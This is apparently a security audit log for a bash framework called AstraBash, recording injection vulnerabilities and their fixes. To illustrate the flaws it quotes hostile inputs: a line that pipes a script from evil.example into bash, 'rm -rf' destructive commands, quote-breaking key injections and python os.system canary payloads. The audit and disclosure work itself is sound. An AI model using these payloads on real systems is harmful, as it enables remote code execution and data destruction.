# Security Audit Log — AstraBash

Periodic audit of `eval` usage and shell-injection surface across the runtime
and modules. Each finding is classified as **FIXED**, **BY DESIGN** (API
contract takes command strings from the caller's own script — same trust
domain), or **VALIDATED** (inputs checked before use).

- **Audit 1 — 2026-12-11 (v2.3.3), scope: `runtime/`, `modules/`, `bin/ab`**
- Method: `rg '\beval ' runtime/ modules/ bin/ab` + manual review of every
  hit, tracing where each interpolated value originates.

---

## FIXED — command injection via `ab::store::import` (critical)

**File:** `modules/store/store.sh` — `ab::store::import FILE [STORE]`

The import loop read `KEY=VALUE` lines from a user-provided file and executed:

```bash
eval "ab::store::set \"${key}\" ${value} 0 \"${store}\""
```

File content is untrusted input. Any of these lines **executed arbitrary
commands** during a plain `ab::store::import env_file`:

```bash
TOKEN=$(curl http://evil.example/payload.sh | bash)
LEGACY=`rm -rf /important/data`
INJ_KEY"; rm -rf /important/data =x
```

The first two executed command substitutions / backticks; the third escaped
the quoting via the KEY and injected into the eval string.

**Fix (v2.3.3):** the loop no longer uses eval at all — keys and values are
parsed with parameter expansion, one pair of matching surrounding quotes is
stripped from values, optional `export ` prefixes are handled, and the value
is stored **literally** via `ab::store::set`. Embedded `$(…)`, backticks and
hostile keys are now inert data.

**Regression test:** `tests/modules/test_store.sh` — "Import (no-eval)" section
writes a malicious import file with `$( )`, backticks and a quote-injecting
key, then asserts (a) no side-effect file was created and (b) the payloads
were stored verbatim.

## FIXED — hostile keys re-parsed by the compat layer (high)

**File:** `runtime/compat.sh` — `ab::compat::assoc_get/set/has/unset/keys`

All associative-array access went through `eval "${_arr}[${_key}]=…"` — any
key containing `"`, `$(`, backticks, `]`, `;` or spaces either broke with a
syntax error or executed injected code. Every registry/store/mutex/template
key in the framework flows through this layer, so the primitive itself was
the largest single injection surface.

**Fix (v2.3.3, bash):** all five operations now resolve the array through a
**nameref** (`local -n`) and index it with quoted expansion — keys and values
are never re-parsed as shell syntax. A memoized `_is_assoc` check (one
`declare -p` fork per distinct array name per process) gates the nameref path
so the hot path stays fork-free; the historical eval path remains only as a
fallback for non-associative/undeclared names and for the zsh branch.

**Known limitation (documented, not fixed here):** the zsh branches of
`compat.sh` still use eval. zsh is not available in this development
environment, so any zsh change here would be unverifiable — migrating the
zsh branches to `typeset -n` is recommended in a CI run that has zsh.

## VALIDATED — eval with name validation

- `runtime/autoload.sh` — autoload stub generation. Function names and module
  ids are validated (`^[a-zA-Z_:][a-zA-Z0-9_:]*$`, `^[a-zA-Z_][a-zA-Z0-9_-]*$`)
  before the eval; unsafe names are skipped with a warning. Interpolated
  values are framework-internal.
- `modules/template/template.sh` — context snapshot restore. Values are
  `%q`-quoted by `push_context` (safe to eval-decode). As of v2.3.3 the KEYS
  are additionally validated (`^[A-Za-z_][A-Za-z0-9_.-]*$`); invalid keys are
  skipped with a `[template] WARN` instead of being interpolated into eval.

## BY DESIGN — eval over caller-provided command strings

- `modules/proc/proc.sh` — `ab::proc::run_parallel CMD…` and
  `ab::proc::run_pipeline CMD…`: the API contract is "run these shell command
  strings", mirroring bash itself. Input comes from the calling script (same
  trust domain), not from external files.

## BY DESIGN — eval as value round-trip with %q

- `bin/ab` (5 sites) — manifest metadata loading:
  `eval "$(source manifest.sh; printf 'id=%q; ver=%q; …')"` — the manifest is
  a repo-controlled file and every value is `%q`-quoted before evaluation.

## BY DESIGN — eval for variable-name indirection (call-by-name)

The classic bash idiom for operating on a caller-named array. Names come from
the calling script itself:

- `modules/arr/arr.sh` (~50 sites), `modules/str/str.sh`, `modules/ui/ui.sh`,
  `modules/queue/queue.sh`, `modules/schema/schema.sh`,
  `modules/pipeline/pipeline.sh`
- `runtime/context.sh`, `runtime/compat.sh` (internal registry/counter names)

`modules/str/str.sh` already prefers namerefs (`declare -n`) where possible.

## BY DESIGN — eval for dynamic function wrapping

- `runtime/profiler.sh` — wraps named functions for profiling (names from the
  internal registry).
- `runtime/events.sh` — one-shot sentinel closure per event (internal counter
  name + event id).
- `runtime/error.sh` — `ab::assert` evaluates the caller's condition string
  (that is the API: pass a shell condition).

## FIXED (follow-up round, 2026-12-12)

- `ab::compat::assoc_count` — recommendation 2 of this log implemented: both
  the array NAME and the output VAR are validated (`^[A-Za-z_][A-Za-z0-9_]*$`)
  before any eval. Invalid VAR → stderr warning, count still printed on
  stdout, rc=1. Invalid array name → warning + count 0.
- The legacy eval fallbacks of `assoc_get/set/has/unset/keys` are now gated by
  `ab::compat::_safe_name` / `_safe_key`: a non-identifier array name can
  never reference a variable (its only possible effect was code injection),
  and fallback-path keys are restricted to an inert charset so they cannot
  break out of the eval templates. The bash 4.3+ nameref fast path still
  accepts arbitrary keys — unchanged. New regression suite:
  `tests/runtime/test_compat.sh` (35 assertions, injection attempts proven
  side-effect free).
- `ab::compat::_fallback_eval` wraps every legacy eval in the `set +u` dance:
  bash fires "unbound variable" on `${undeclared[sub]}` even WITH a `:-`
  default, which previously violated the documented "prints empty string"
  contract under `set -euo pipefail`.

## FIXED (follow-up round, 2026-12-13 — Audit 2, scope: `modules/` name-eval + `set -e` batch)

- `ab::queue::to_array` and `ab::pipeline::to_array` — **command injection,
  critical, CONFIRMED EMPIRICALLY.** Both functions interpolated the
  caller-supplied ARRAY_NAME into `eval "${arr_name}=()"` and passed it to
  `read -ra`. During this audit a canary test executed the hostile name
  `x]; touch /tmp/canary; true` against the REAL module and the canary file
  appeared — the injection was live, not theoretical. The previous round's
  compat-layer reasoning applies verbatim: a name that is not a plain
  identifier can never reference a real array, so its only possible effect
  was executing attacker text; a name that failed to parse additionally
  aborted the user's script under `set -e` (eval syntax error rc=2). Both
  functions now gate with `^[A-Za-z_][A-Za-z0-9_]*$` → stderr warning + rc=1.
  Canary-proofed regressions in `tests/modules/test_queue.sh` and
  `tests/modules/test_pipeline.sh`. (Recommendation 1 above is hereby
  partially implemented for `queue` via validation rather than namerefs —
  `read -ra NAME` cannot take a nameref, so the gate is the correct tool.)
- `modules/http` `_ab_http_curl` — bare `raw="$(curl ...)"` aborted the
  user's script under `set -e` on network errors before status bookkeeping;
  rc now propagates explicitly and `_AB_HTTP_LAST_STATUS` always reflects
  curl's `000` convention when no response arrived.
- `modules/http` `download` — `capability::get` returns 1 BY DESIGN with no
  backend; the bare assignment aborted instead of reaching the `*` fallback
  (same class as the five capability fixes of 2026-12-12).
- `modules/task` `reduce` / `throttle` / `wait` / `status` / `exit_code` —
  callback-failure abort, awk rate abort (with awk-program injection surface
  now guarded), and three `[[ -f ]] && var=$(cat ...)` TOCTOU races with
  concurrent task cleanup. All degrade to their documented contracts.

## FIXED (follow-up round, 2026-12-13 — Audit 3, scope: `store/dotenv/json/env` set -e batch + interpreter-source injection)

Scope: the second `modules/` batch of the set -e command-substitution audit
(store, dotenv, json, env — suggested by the 2026-12-13 00:00 run) plus a
full re-review of the json backend runners.

- **Interpreter-source injection in `modules/json` — critical, CONFIRMED
  EMPIRICALLY.** The python/node backend runners interpolated caller data
  directly into interpreter source: `ab::json::set` built
  `d['${key}']='${value}'`, `delete` built `d.pop('${key}', None)`,
  `array_push` built `d.append('${value}')`, `merge` fed
  `json.loads('''${json1}''')`, and `get` built the path as
  `data['${part}']` / `d['${part}']`. During this audit a canary test
  executed the hostile VALUE `x'; import os; os.system('touch canary'); 'y`
  through the real `ab::json::set` python branch and the canary file
  appeared while the function still returned valid output. The realistic
  untrusted flow: `ab::json::from_env` feeds arbitrary environment-variable
  values into `ab::json::set`. **Fix:** data now travels exclusively through
  argv (`sys.argv[1]` / `process.argv`) — `_ab_json_run_set_python`,
  `_ab_json_run_delete_python`, `_ab_json_run_push_python`,
  `_ab_json_run_merge_python`, `_ab_json_run_python_path`,
  `_ab_json_run_node_path`. Adversarial keys/values round-trip verbatim.
  Canary-proofed regressions in `tests/modules/test_json.sh` (15 new
  assertions).
- **BY DESIGN (documented): `ab::json::query` still takes an arbitrary
  expression** (`result = (${expr})` / `const r = ${expr};`). This is the
  module's contract — an arbitrary query interface, the same trust domain
  as a jq filter typed by the caller. Callers must not pass untrusted
  strings to `query` (unlike `get`/`set`/`delete`/`push`/`merge`, which
  now neutralize untrusted data).
- **Residual (low): jq-filter string interpolation.** `get`/`set`/`delete`
  on the jq backend build `.${key}` filters; jq is a declarative query
  language with no side effects, so this is a crash/alteration surface, not
  code execution. Valid keys are unaffected; hostile keys fail cleanly with
  rc=1. Callers with untrusted keys should pre-validate or use the
  argv-hardened python path.
- **set -e batch for `store/dotenv/json/env` (34 raw sites scanned → 8 real
  fixes + 3 export/unset guards):** store L2 `head`/`tail` reads
  (TOCTOU against concurrent eviction — get/keys/values/dump/ttl_get/
  evict_expired/export all rescued), `dotenv::validate` (aborted in its
  core scenario — a missing required key), `dotenv::load` invalid
  identifiers (export failure), `dotenv::set`/`unset` unwritable
  directories (touch/redirect/mv — now fail fast rc=1), `dotenv::diff`
  missing files, `json::has`/`type`/`from_env` producer failures,
  `env::unset`/`env::restore` readonly vars, `env::defaults`/`from_file`
  bad-substitution on invalid keys. Reproduced deterministically via a
  head-mock harness and real `set -euo pipefail` subshells.
- **`modules/task` counter lock (BACKLOG item):** the id counter's
  read-increment-write cycle is now guarded by an atomic `mkdir` lock for
  the documented `ab::task::run_async … &` pattern (bounded 25×10 ms wait,
  dead-holder degradation, EXIT-trap cleanup). 10 concurrent spawns →
  10 unique ids (regression test).

## FIXED (follow-up round, 2026-12-14 — Audit 4, scope: regression review of 2.3.8 + arr/file)

The scheduled test run re-reviewed the 2.3.8 injection fix and found it
incomplete, then audited `modules/arr` and `modules/file`. Everything below
was confirmed with executable canaries before fixing.

- **jq filter injection in `ab::json::get` / `set` / `delete` (high).**
  The 2.3.8 fix closed the python/node paths but left the jq branch
  interpolating the caller's key straight into filter text (`.${key}`,
  `del(.${key})`). The 2.3.8 release note had classified this "residual
  (low)" — that judgment was wrong. Verified locally: the key
  `zzz // $ENV.HOME` executed as an arbitrary jq expression and printed
  `$HOME` (environment exfiltration); `del('keep, .a')` deleted keys the
  caller never named (arbitrary `delpaths`); on jq builds that ship the
  `system()` builtin the same vector is command execution. Fix: keys are
  split into path parts and passed via jq `--args` positional arguments;
  `getpath`/`setpath`/`delpaths` walk them (dots split, standalone `[N]`
  parts numeric — the documented bracket form). Keys reach jq as data.
- **Python source injection in `ab::json::array_get` (critical).**
  The index was interpolated into python source
  (`json.load(sys.stdin)[${idx}]`); the payload
  `0 or __import__("os").system("touch canary")` executed code — canary
  file created during this audit. Same class 2.3.8 fixed for set/delete/
  push/merge/get but missed here. Fix: the index must be a plain integer
  (`^-?[0-9]+$`, checked before any backend dispatch) and travels via
  argv / `--argjson` only.
- **Source injection via `ab::json::pretty` indent (high).** The indent
  argument was interpolated into python source and node source; the
  payload `(1 if False else __import__('os').system('touch canary'))` is
  valid in the exact construction the module builds (verified against
  the raw construction; the module path requires a python/node backend).
  Fix: non-negative-integer guard before dispatch; indent travels via
  argv (`int(sys.argv[1])` / `parseInt(process.argv[1])`).
- **`modules/arr` sort family silently dropped every element but the
  first (critical data loss).** `sort`, `sort_desc` and `sort_by` fed
  multi-line output into ONE `read -ra` — `read` consumes a single line,
  so sorting `(banana apple cherry)` produced `(apple)`. The old test
  asserted only the first element and passed. Fix: while-read loop that
  collects every line; empty arrays stay truly empty (no phantom `""`
  element). Full-array regression tests added.
- **`ab::arr::split` never split single-line input (high).** The
  while-read loop yields one element per LINE, so `"x=1,y=2"` stayed one
  element. Fix: `read -ra` with `IFS=${delim}` (empty fields preserved,
  trailing delimiter adds no trailing empty, empty input → empty array).
- **`ab::arr::random` aborted the caller on an empty array (medium).**
  `$((RANDOM % 0))` is a division by zero — killed the caller under
  `set -e` (script-level death, confirmed). Fix: warn + rc 1.
- **`ab::arr::map` / `ab::arr::reduce` callback behavior was
  caller-context dependent (medium).** Called inside `||`/`if`, bash
  suppresses `set -e` for the whole function (callback failure silently
  tolerated); called as a plain `x="$(map ...)"` assignment it killed
  the caller. Fix: explicit rc capture — the callback's rc propagates,
  partial results are assigned/printed, the caller never aborts (same
  contract `task::reduce` has had since 2.3.6). Documented in
  `docs/api/modules/arr.md`.
- **`ab::file::backup` aborted on an unwritable backup dir (medium).**
  `mkdir`/`cp` ran unguarded under `set -e`. Fix: clean rc=1 with a
  typed `ERR_FILE_NOT_WRITABLE` error; the timestamp read is rescued.

## FIXED (follow-up round, 2026-12-15 — Audit 5, scope: regression review of 2.3.10 + trailing `[[ ]] &&` sweep)

The scheduled test run (flakiness probe: 5×5 rounds of
`runtime/test_lock.sh`, `runtime/test_kernel.sh`, `integration/test_stress.sh`
— zero variance) reviewed the 2.3.10 hardening commit and found the same
injection class still alive in a sibling module, then swept the whole tree
for the trailing-`[[ ]] &&` pattern mechanically (`scan_trailing_and.py`:
250 sites, 18 on function exit paths, 8 real).

- **Command execution through `ab::arr` array-name arguments (critical,
  canary-confirmed).** `arr` was the one module from the name-eval family
  (queue 2.3.6, json 2.3.8, schema/ui 2.3.10) that never got gates. The
  read path executed command substitutions: `ab::arr::first
  'evil[$(touch canary)]'` created the canary on bash 5.2; the mutation
  path is parser-blocked on 5.2 but unsafe on older bash. All 32 public
  entry points now share `_ab_arr_gate` (`^[A-Za-z_][A-Za-z0-9_]*$`, WARN +
  rc=1); `contains` additionally stopped splicing its VALUE into the eval
  (elements extracted name-only, compared as data). 23 canary regression
  assertions in `tests/modules/test_arr.sh`.
- **`ab::ini::to_json` emitted invalid JSON for backslash/newline/tab/
  control-char values (high).** Only `"` was escaped — `C:\path` emitted
  `\p` and raw newlines broke every parser. `_ab_ini_json_escape` doubles
  backslashes first, then quotes, walks control chars to `\n`/`\t`/`\r`/
  `\uXXXX`; sections and keys escaped too. Verified by round-tripping
  hostile values through `ab::json::validate` / `ab::json::get` (8 new
  assertions).
- **Trailing `[[ ]] &&` on the exit path of 8 functions returned 1 in
  normal states and killed bare `set -e` callers.** Fixed: `dotenv::list`
  (stray last line), `file::delete` (missing path — rm -f is idempotent),
  `path::split` (trailing/double slash), `store::list_stores`,
  `_ab_watch_dir_delta` (last path unmodified), `events::history` (empty
  ring slot), `registry::list_loaded` (ts=0 entry), `cli::complete` (no
  match). Explicit `return 0` + child-shell bare-call regression tests.
  Left untouched by design: rc-as-boolean predicates
  (`validate::is_port` / `is_cidr`, `os::is_wsl` / `is_docker` /
  `is_container`, `sys::is_wsl`) and sites already ending in `|| true`.
- **`ab::arr::slice` returned the whole array for negative starts**
  (`[@]:-2` is the `:-` default operator, not an offset) — offset now
  space-separated, negative lengths rejected (impossible on bash arrays);
  `ab::arr::chunk` size 0 (infinite loop) and non-integer sizes rejected.

## FIXED (follow-up round, 2026-12-17 — Audit 6, scope: crypto hmac python-source injection + `set -e` batch 6)

The scheduled development run (05:00 +08:00) continued the `set -e`
command-substitution hardening across the remaining `modules/` code files
(ansi/assert/bench/cli/color/crypto/fmt/format/log — cli fully clean, every
call site is `ab::compat::assoc_get`, which returns 0 on all paths including
unsafe keys in the legacy fallback) and found a live injection site.

- **Arbitrary python execution through `ab::crypto::hmac_sha256` (critical,
  canary-confirmed).** The python3 fallback branch embedded MSG and KEY
  directly into the python source passed to `python3 -c` (interpolated
  between the quotes of the bytes literals), so any message or key
  containing a single quote broke out of the literal and ran as python:
  msg `x'; import os; os.system('touch /tmp/canary'); '` created the
  canary file before the fix (reproduced in an openssl-less environment so
  the python branch was selected — the openssl branch always passed values
  as argv and was never affected). The python source is now a FIXED string;
  both values flow through `AB_CRYPTO_HMAC_KEY` / `AB_CRYPTO_HMAC_MSG`
  environment variables (`os.environ.get(...).encode('utf-8')`), the same
  transport the `net::port_open` fix (2.3.22) uses. Digest parity verified:
  openssl branch, python branch and a pure-python reference all agree on
  HMAC-SHA256(key="k1", msg="hello") = 958a91d0…; hostile inputs
  (quotes/semicolons/backslashes/unicode) now yield valid 64-hex digests
  instead of a python SyntaxError. Regression: canary-file test +
  source-level grep + known-digest assertion in `tests/modules/test_crypto.sh`.
- **`ab::crypto::sha1` / `ab::crypto::md5` — designed error path unreachable
  under `set -e` (medium).** `backend="$(ab::capability::get …)"` aborted
  the caller with rc=1 and no message when the capability had no backend;
  the `*) ab::error::throw "No … backend"` branch below was dead code under
  errexit. Fixed with `|| backend=""` so the case falls through to the
  designed `ERR_UNSUPPORTED` throw. Child-shell regression asserts the
  message (registry-forced `none` backend).
- **`ab::assert::output_eq` / `output_contains` aborted on a failing
  command (medium).** `actual="$("$@" 2>/dev/null)"` killed the caller
  under `set -e` before the comparison — a failing command under test must
  be recorded as a failed assertion (`Expected: …` message, rc=1), not
  abort. Fixed with `|| true`.
- **`ab::bench` — raw `$2: unbound variable` deaths for missing args
  (low).** `run`/`warmup`/`compare`/`report`/`baseline`/`assert_faster` now
  emit usage lines (`[bench::X] usage: …`) and reject non-numeric
  ITERATIONS with rc=1, per the framework's gate convention.
- **`ab::color::hex` / `hex_bg` / `gradient` — `16#` arithmetic abort on
  invalid hex (medium).** `local r=$((16#zz))` is a hard arithmetic error
  under `set -e`. All three now gate `^[0-9A-Fa-f]{6}$` before the
  arithmetic; `rgb`/`rgb_bg` validate 0-255 channels and `color256`/
  `color256_bg` validate N — all with WARN + rc=1.
- **Reviewed and left as-is (benign):** `fmt.sh:434` nests
  `$(ab::fmt::terminal_width)` inside `$(( ))` — terminal_width provably
  always returns 0 (tput→COLUMNS fallback chain ends in printf);
  `fmt::table`'s `row_count=$(… / ncols)` is guarded by the documented
  `ncols==0 → return 1` early return; `format.sh` divisions are guarded;
  `log.sh` command substitutions are protected or constant-input.

## Recommendations (next runs)

1. ~~Migrate the remaining array-name evals (`arr`, `schema`, `ui`, `queue`)
   to namerefs (`local -n`) where bash ≥ 4.3 semantics suffice.~~ — gated
   with strict-identifier checks everywhere (queue 2.3.6, json 2.3.8,
   schema/ui 2.3.10, arr 2.3.11); the nameref migration remains the
   structural end-state.
2. ~~Validate `ab::compat::assoc_count NAME VAR`~~ — DONE 2026-12-12 (see
   FIXED above); the same `_safe_name`/`_safe_key` gates now cover the
   fallback paths of all `assoc_*` helpers.
3. Add a zsh CI job (zsh 5.0+) so the zsh branches of `compat.sh` can be
   hardened and verified; then migrate them to `typeset -n`.
4. Keep this log updated whenever a new `eval` is introduced — the PR checklist
   in CONTRIBUTING should link here.
5. `tests/bench_advanced.sh` is OOM-killed (exit 137) on constrained runners
   late in its run — out of `tests/runner.sh` scope but should be split or
   capped before being wired into CI.
